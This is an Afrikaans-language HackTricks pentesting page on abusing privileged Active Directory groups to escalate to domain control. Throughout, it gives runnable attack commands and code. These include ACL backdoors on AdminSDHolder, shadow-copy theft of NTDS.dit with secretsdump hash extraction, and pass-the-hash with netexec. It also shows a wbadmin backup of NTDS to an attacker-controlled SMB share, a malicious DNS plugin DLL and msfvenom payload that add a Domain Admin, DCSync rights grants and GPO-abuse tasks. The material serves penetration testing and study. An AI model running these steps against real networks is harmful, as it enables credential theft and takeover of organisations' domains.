# <span class="translation-source-anchor" id="privileged-groups"></span>Bevoorregte groepe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Bekende groepe met administratiewe voorregte

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Hierdie groep is gemagtig om rekeninge en groepe te skep wat nie administrateurs op die domein is nie. Daarbenewens maak dit plaaslike aanmelding by die Domain Controller (DC) moontlik.

Om die lede van hierdie groep te identifiseer, word die volgende opdrag uitgevoer:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Die byvoeging van nuwe gebruikers word toegelaat, asook plaaslike aanmelding by die DC.<sup>[[1]](#references)</sup>

’n Voorwaardelike pad van rekeningbestuur na plaaslike administrateurtoegang is ’n **gewone groep waaraan die reg gedelegeer is om ’n rekenaar se LAPS-wagwoord te lees**. Kontroleer effektiewe regte om lidmaatskap van daardie spesifieke groep te wysig, of dit beskerm word, en of ’n nuwe of beheerde rekening werklik daarby kan aansluit. Verfris die rekening se token voordat jy die teikenrekenaar se LAPS-leestoestemming toets. Vir geënkripteerde Windows LAPS is leesregte vir die gids en die magtiging om die wagwoord te dekripteer afsonderlike vereistes; groeplidmaatskap of lidmaatskap van Account Operators alleen bewys nie een van die twee nie. Sien [Microsoft se omvang van Account Operators](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) en [Windows LAPS-afvaardiging](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder-groep

Die Toegangsbeheerlys (ACL) van die **AdminSDHolder**-groep is van kritieke belang, aangesien dit toestemmings vir alle "beskermde groepe" binne Active Directory bepaal, insluitend groepe met hoë voorregte. Hierdie meganisme verseker die sekuriteit van hierdie groepe deur ongemagtigde wysigings te voorkom.

’n Aanvaller kan dit uitbuit deur die ACL van die **AdminSDHolder**-groep te wysig en ’n standaardgebruiker volle toestemmings te gee. Dit sal daardie gebruiker effektief volle beheer oor alle beskermde groepe gee. As hierdie gebruiker se toestemmings verander of verwyder word, sal dit binne ’n uur outomaties herstel word weens die stelsel se ontwerp.<sup>[[14]](#references)</sup>

Onlangse Windows Server-dokumentasie beskou steeds verskeie ingeboude operateursgroepe as **beskermde** objekte (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins`, ens.). Die **SDProp**-proses loop by verstek elke 60 minute op die **PDC Emulator**, stel `adminCount=1`, en deaktiveer oorerwing op beskermde objekte. Dit is nuttig vir sowel volharding as om na verouderde bevoorregte gebruikers te soek wat uit ’n beskermde groep verwyder is, maar steeds die ACL behou waarvoor oorerwing gedeaktiveer is.<sup>[[12]](#references)</sup>

Opdragte om die lede te hersien en toestemmings te wysig, sluit in:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

’n Skrip is beskikbaar om die herstelproses te bespoedig: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Vir meer besonderhede, besoek [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD-herwinningsblik

Die sigbaarheid van geskrapte voorwerpe word deur effektiewe gidsregte beheer; ’n groepnaam alleen bewys nie dat die huidige identiteit ’n voorwerp kan lys of herstel nie. AD Recycle Bin moes voor die skrapping geaktiveer gewees het vir volledige herstel, en ’n herstel vereis ook Reanimate-Tombstones op die naamkontekswortel, hernoemingsregte en CREATE_CHILD op die bestemminghouer. [Microsoft se riglyne oor die herwinningsblik](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) en [magtigingsreëls vir die ongedaan maak van skrappings](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) onderskei tussen hierdie voorwaardes. ’n Gemagtigde identiteit met leestoegang tot geskrapte voorwerpe kan rekords inspekteer wat sensitiewe inligting kan onthul:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Dit is nuttig om **vorige voorregpaaie te herwin**. Geskrapte objekte kan steeds `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, ou SPN's of die DN van ’n geskrapte bevoorregte groep blootlê, wat later deur ’n ander operateur herstel kan word.

Toepassing-gedefinieerde attribute kan ook ou aanmeldbewysmateriaal behou terwyl ’n objek in die geskrapte toestand bly. Behandel dit as ’n afsonderlike ondersoekwenk: die huidige identiteit moet toegelaat word om die geskrapte objek **te lys** én daardie attribuut te lees, die waarde moet ’n bruikbare aanmeldbewys wees, en ’n steeds aktiewe prinsipaal moet dit aanvaar. Groeplidmaatskap of ’n geskrapte rekeningnaam alleen bewys nie een van hierdie stappe nie; vermy dit om aanmeldbewyswaardes tydens roetine-opnoeming te vertoon. [Microsoft se dokumentasie oor die Herwinningsdrom](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) beskryf attribuutbewaring ná skrapping.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Herlewing van ’n verwyderde rekening deur gedelegeerde ACL’s

’n ACL-nutsding se `WRITE`-resultaat vir ’n verwyderde rekening is ’n leidraad, nie bewys dat alle toestemmings vir herstel van verwydering van krag is nie.<sup>[[18]](#references)</sup> Inspekteer die verwyderde objek se ACL en `lastKnownParent` direk; BloodHound-paaie kan ACL’s van verwyderde objekte weglaat.<sup>[[19]](#references)</sup> ’n Herstelde rekening kan sy wagwoordhash behou, maar die herstel daarvan openbaar nie die wagwoord nie en verleen ook nie regte om die wagwoord terug te stel nie. Geldige geloofsbriewe is steeds nodig om te staaf.<sup>[[19]](#references)</sup>

Om verborge verwyderde rekeninge op te som en die herlewingsreg vanaf Linux te bevestig, gebruik `bloodyAD` met die LDAP-kontroles vir herwonne objekte en gedeaktiveerde skakels. Herstel dan die gekose rekening met sy `sAMAccountName`. Vervang die voorbeelddomein, gasheer en identiteit met dié van die beoordeelde omgewing; verifieer die teiken-DN en `lastKnownParent` voor die skryfbewerking.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Toegang tot die domeinbeheerder

Toegang tot lêers op die DC is beperk, tensy die gebruiker deel is van die `Server Operators`-groep, wat die toegangsvlak verander.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Voorregte-eskalasie

Met `PsService` of `sc` van Sysinternals kan ’n mens diensregte inspekteer en wysig. Die `Server Operators`-groep het byvoorbeeld volle beheer oor sekere dienste, wat die uitvoering van arbitrêre opdragte en voorregte-eskalasie moontlik maak:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Hierdie opdrag wys dat `Server Operators` volle toegang het, wat die manipulering van dienste vir verhoogde voorregte moontlik maak.

## Backup Operators

Lidmaatskap van `Backup Operators` kan `SeBackupPrivilege` en `SeRestorePrivilege` op ’n gasheer verleen, afhangend van die plaaslike beleid en die aanmeldingsessie. Kontroleer die **effektiewe token van die proses wat die opdragte uitvoer** met `whoami /groups` en `whoami /priv`: lidmaatskap alleen bewys nie dat `SeBackupPrivilege` teenwoordig en geaktiveer is nie. As die voorreg teenwoordig maar gedeaktiveer is, kan dit in daardie token geaktiveer word; as dit afwesig of verwyder is, kan hierdie rugsteunbewerkings dit nie gebruik nie. `SeBackupPrivilege` ondersteun beskermde **leesbewerkings** deur rugsteunbewuste API’s (byvoorbeeld `FILE_FLAG_BACKUP_SEMANTICS` of `robocopy /B`); `SeRestorePrivilege` is ’n afsonderlike voorreg vir herstel-/skryfbewerkings. Gewone gidslyste en kopieerbewerkings gebruik nie noodwendig rugsteunsemantiek nie.<sup>[[1]](#references)</sup>

Om groeplede te lys, voer uit:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Plaaslike aanval

Op ’n gasheer waar die effektiewe token `SeBackupPrivilege` het, kan die volgende rugsteunbewuste kopie ’n beskermde lêer lees:

1. Voer die nodige biblioteke in:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. As die voorreg teenwoordig maar gedeaktiveer is, aktiveer dit en verifieer die toestand daarvan in hierdie proses:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Kopieer ’n lêer uit ’n beperkte gids, byvoorbeeld:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD-aanval

`NTDS.dit` is die Active Directory-databasis op ’n **domeinbeheerder (DC)**. Hierdie metode vereis ’n geskikte token op die DC en toegang tot die volume wat die databasis bevat; lidmaatskap van Backup Operators elders verleen nie toegang tot ’n spesifieke DC nie. ’n Regstreekse databasis is gewoonlik gesluit, dus gebruik ’n toeganklike skadukopie of ’n ander rugsteunfasiliteit voordat jy dit kopieer. Die skep of beskikbaarstelling van ’n skadukopie hang ook af van die gasheer se VSS-konfigurasie en die oproeper se regte. Die voorbeeld hieronder veronderstel dat die DC `NTDS.dit` op `C:` onder `\Windows\NTDS` stoor; pas die volume en pad aan indien dit nie die geval is nie.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Gebruik van diskshadow.exe

1. Indien dit toegelaat word, skep en stel ’n skadukopie van die DC se `C:`-skyf as `F:` beskikbaar:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Kopieer `NTDS.dit` vanaf die skadu-kopie:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Alternatiewelik, gebruik `robocopy` vir lêerkopiëring:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Stoor die DC se `SYSTEM`-korf vir vanlyn onttrekking. `SAM` is die plaaslike rekeningdatabasis op lidstelsels; ’n DC se `SAM`-korf is nie ’n plaasvervanger vir `NTDS.dit` of ’n bron van die domein-Administrator-hash nie:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Dra `ntds.dit` en `SYSTEM.SAV` oor na die ontledingsgasheer en onttrek domeinrekening-hashes. ’n Gestoorde `SAM`-korf vanaf ’n lidstelsel, met sy ooreenstemmende `SYSTEM`-korf, lewer eerder plaaslike rekening-hashes:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Indien ’n **domein**-Administrator-hash uit `NTDS.dit` herwin is, kan dit vir domeinverifikasie getoets word. ’n Plaaslike Administrator-hash uit `SAM.SAV` is ’n ander geloofsbrief en verifieer nie as die domein-Administrator nie.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Gebruik wbadmin.exe

1. Stel ’n NTFS-lêerstelsel vir die SMB-bediener op die aanvallermasjien op en kas SMB-bewyse op die teikenmasjien.
2. Gebruik `wbadmin.exe` vir stelselrugsteun en `NTDS.dit`-onttrekking:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Vir ’n praktiese demonstrasie, sien [DEMONSTRASIEVIDEO MET IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Lede van die **DnsAdmins**-groep kan hul voorregte uitbuit om ’n arbitrêre DLL met SYSTEM-voorregte op ’n DNS-bediener te laai, wat dikwels op Domeinbeheerders gehuisves word. Hierdie vermoë bied aansienlike uitbuitingspotensiaal.

Gebruik die volgende om lede van die DnsAdmins-groep te lys:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Voer arbitrêre DLL uit (CVE‑2021‑40469)

> [!NOTE]
> Hierdie kwesbaarheid maak dit moontlik om arbitrêre kode met SYSTEM-voorregte in die DNS-diens uit te voer (gewoonlik binne die DC’s). Hierdie probleem is in 2021 reggestel.

Lede kan die DNS-bediener ’n arbitrêre DLL laat laai (plaaslik of vanaf ’n afgeleë deelbron) deur opdragte soos die volgende te gebruik:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Dit is nodig om die DNS-diens te herbegin (waarvoor moontlik bykomende toestemmings nodig is) sodat die DLL gelaai kan word:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Vir meer besonderhede oor hierdie aanvalvektor, verwys na ired.team.

#### Mimilib.dll

Dit is ook moontlik om mimilib.dll vir opdraguitvoering te gebruik deur dit te wysig om spesifieke opdragte of omgekeerde skulpe uit te voer. [Lees hierdie plasing](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) vir meer inligting.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>WPAD-rekord vir MitM

DnsAdmins kan DNS-rekords manipuleer om Man-in-the-Middle-aanvalle (MitM) uit te voer deur ’n WPAD-rekord te skep nadat die globale navraagblokkeerlys gedeaktiveer is. Gereedskap soos Responder of Inveigh kan gebruik word om netwerkverkeer te bedrieg en vas te vang.

### <span class="translation-source-anchor" id="event-log-readers"></span>Gebeurtenislogboeklesers
Lede kan toegang tot gebeurtenislogboeke verkry en moontlik sensitiewe inligting vind, soos wagwoorde in gewone teks of besonderhede oor opdraguitvoering:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

Hierdie groep kan DACL's op die domeinobjek wysig, wat moontlik DCSync-regte kan verleen. Tegnieke vir voorregte-eskalasie wat hierdie groep uitbuit, word in die Exchange-AD-Privesc GitHub-bewaarplek uiteengesit.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

As jy as lid van hierdie groep kan optree, is die klassieke misbruik om ’n aanvaller-beheerde sekuriteitsprinsipaal die replikasieregte toe te ken wat nodig is vir [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Histories het **PrivExchange** toegang tot posbusse, afgedwonge Exchange-stawing en LDAP-aflos gekombineer om by hierdie selfde primitief uit te kom. Selfs waar daardie aflosroete versag is, bly direkte lidmaatskap van `Exchange Windows Permissions` of beheer oor ’n Exchange-bediener ’n waardevolle roete na domeinreplikasieregte.

## Hyper-V Administrators

Hyper-V Administrators het volle toegang tot Hyper-V, wat uitgebuit kan word om beheer oor gevirtualiseerde Domain Controllers te verkry. Dit sluit in die kloning van aktiewe DC’s en die onttrekking van NTLM-hashes uit die NTDS.dit-lêer.

### <span class="translation-source-anchor" id="exploitation-example"></span>Uitbuitingsvoorbeeld

Die praktiese misbruik behels gewoonlik **vanlyn toegang tot DC-skywe/kontrolepunte** eerder as ou LPE-toertjies op gasheervlak. Met toegang tot die Hyper-V-gasheer kan ’n operateur ’n gevirtualiseerde Domain Controller se kontrolepunt skep of dit uitvoer, die VHDX koppel en `NTDS.dit`, `SYSTEM` en ander geheime onttrek sonder om aan LSASS binne die gas te raak:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Van daar af, hergebruik die `Backup Operators`-werkvloei om `Windows\NTDS\ntds.dit` en die register-hives vanlyn te kopieer. Verwante werkvloei vir rugsteunlêers:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Hierdie groep laat lede toe om Groepbeleide in die domein te skep. Sy lede kan egter nie Groepbeleide op gebruikers of groepe toepas of bestaande GPO’s wysig nie.

Die belangrike nuanse is dat die **skepper die eienaar van die nuwe GPO word** en gewoonlik genoeg regte kry om dit daarna te wysig. Dit beteken dat hierdie groep interessant is wanneer jy óf kan:

- ’n kwaadwillige GPO skep en ’n admin oortuig om dit aan ’n teiken-OU/domein te koppel
- ’n GPO wysig wat jy geskep het en wat reeds op ’n nuttige plek gekoppel is
- ’n ander gedelegeerde reg misbruik wat jou toelaat om GPO’s te koppel, terwyl hierdie groep jou die wysigingskant bied

Praktiese misbruik behels gewoonlik die byvoeging van ’n **Immediate Task**, **opstartscrip**, **plaaslike admin-lidmaatskap** of ’n verandering aan **gebruikersregtoewysings** deur beleidslêers wat deur SYSVOL ondersteun word.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

As jy die GPO handmatig deur `SYSVOL` wysig, onthou dat die verandering op sigself nie genoeg is nie: `versionNumber`, `GPT.ini` en soms `gPCMachineExtensionNames` moet ook opgedateer word, anders sal kliënte die beleidsverversing ignoreer.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Organisasiebestuur

In omgewings waar **Microsoft Exchange** ontplooi is, het ’n spesiale groep bekend as **Organization Management** beduidende vermoëns. Hierdie groep het die voorreg om **toegang tot die posbusse van alle domeingebruikers te verkry** en behou **volle beheer oor die 'Microsoft Exchange Security Groups' Organizational Unit** (OU). Hierdie beheer sluit die **`Exchange Windows Permissions`**-groep in, wat vir voorregte-eskalasie uitgebuit kan word.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Voorreguitbuiting en opdragte

#### Print Operators

Lede van die **Print Operators**-groep het verskeie voorregte, waaronder **`SeLoadDriverPrivilege`**, wat hulle toelaat om **plaaslik by ’n Domain Controller aan te meld**, dit af te skakel en drukkers te bestuur. Om hierdie voorregte uit te buit, veral as **`SeLoadDriverPrivilege`** nie in ’n konteks sonder verhoogde voorregte sigbaar is nie, is dit nodig om User Account Control (UAC) te omseil.<sup>[[1]](#references)</sup>

Om die lede van hierdie groep te lys, word die volgende PowerShell-opdrag gebruik:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Op Domain Controllers is hierdie groep gevaarlik omdat die verstek Domain Controller Policy **`SeLoadDriverPrivilege`** aan `Print Operators` toeken. As jy ’n verhoogde token vir ’n lid van hierdie groep bekom, kan jy die voorreg aktiveer en ’n ondertekende-maar-kwesbare drywer laai om na kernel/SYSTEM oor te skakel.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Raadpleeg [Access Tokens](../windows-local-privilege-escalation/access-tokens.md) vir besonderhede oor tokenhantering.

#### Remote Desktop Users

Lede van hierdie groep kry toegang tot rekenaars via Remote Desktop Protocol (RDP). PowerShell-opdragte is beskikbaar om hierdie lede te lys:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Verdere insigte oor die uitbuiting van RDP kan in toegewyde penetrasietoetsingshulpbronne gevind word.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Gebruikers vir afstandbestuur

Lede kan toegang tot rekenaars verkry via **Windows Remote Management (WinRM)**. Die enumerering van hierdie lede word bereik deur:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Vir uitbuitingstegnieke wat met **WinRM** verband hou, moet spesifieke dokumentasie geraadpleeg word.

#### Server Operators

Hierdie groep het toestemmings om verskeie konfigurasies op Domain Controllers uit te voer, insluitend rugsteun- en herstelvoorregte, die verandering van stelseltyd en die afskakeling van die stelsel.<sup>[[1]](#references)</sup> Om die lede op te som, is die volgende opdrag beskikbaar:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Op domeinkontroleerders erf `Server Operators` gewoonlik genoeg regte om **dienste te herkonfigureer of te begin/stop**, en ontvang hulle ook `SeBackupPrivilege`/`SeRestorePrivilege` deur die verstekbeleid vir domeinkontroleerders. In die praktyk maak dit hulle ’n brug tussen **misbruik van diensbeheer** en **NTDS-onttrekking**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Die versuim om dienste te lys, sluit nie toegang tot ’n **bekende diens** uit nie. Die Service Control Manager kontroleer `SC_MANAGER_ENUMERATE_SERVICE` afsonderlik vir lysdoeleindes van `SC_MANAGER_CONNECT`; wanneer ’n benoemde diens oopgemaak word, word sy eie regte gekontroleer, insluitend `SERVICE_CHANGE_CONFIG` en `SERVICE_START`. Gaan die effektiewe token en daardie diens se ACL na, selfs wanneer ’n algemene `sc.exe query` misluk. Konfigurasieregte alleen is bloot ’n moontlike leidraad: die diensidentiteit, begin-/stopregte en ’n bruikbare sneller bepaal steeds of ’n oorgang na hoër voorregte moontlik is. Sien [Microsoft se verwysing oor diens-toegangsregte](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

As ’n diens-ACL hierdie groep veranderings-/beginregte gee, stel die diens se opdrag op ’n arbitrêre opdrag, begin dit as `LocalSystem` en herstel dan die oorspronklike `binPath`. As diensbeheer beperk is, gebruik die `Backup Operators`-tegnieke hierbo om `NTDS.dit` te kopieer.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [ired.team – Bevoorregte rekeninge en tokenvoorregte](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Misbruik van SeLoadDriverPrivilege vir voorregte-escalasie](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Misbruik van GPO-toestemmings](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO-misbruik, Deel 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – ’n Rooispanlid se gids tot GPO’s en OU’s](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – ZwLoadDriver-funksie](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Anonieme LDAP → Wagwoordbespuiting → SeBackupPrivilege → Domeinadministrateur](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Bylae C: Beskermde rekeninge en groepe in Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Hoe om AdminSDHolder te misbruik en ’n agterdeur te gee om volgehoue domeinadministrateurtoegang te verkry](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Misbruik van DnsAdmins-voorregte vir eskalasie in Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – Inligting oor misbruik van GenericAll-rand](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Ongedokumenteerde NT-internals – NtLoadDriver-funksie (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Magtigingsreëls vir herstel van geskrapte voorwerpe](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
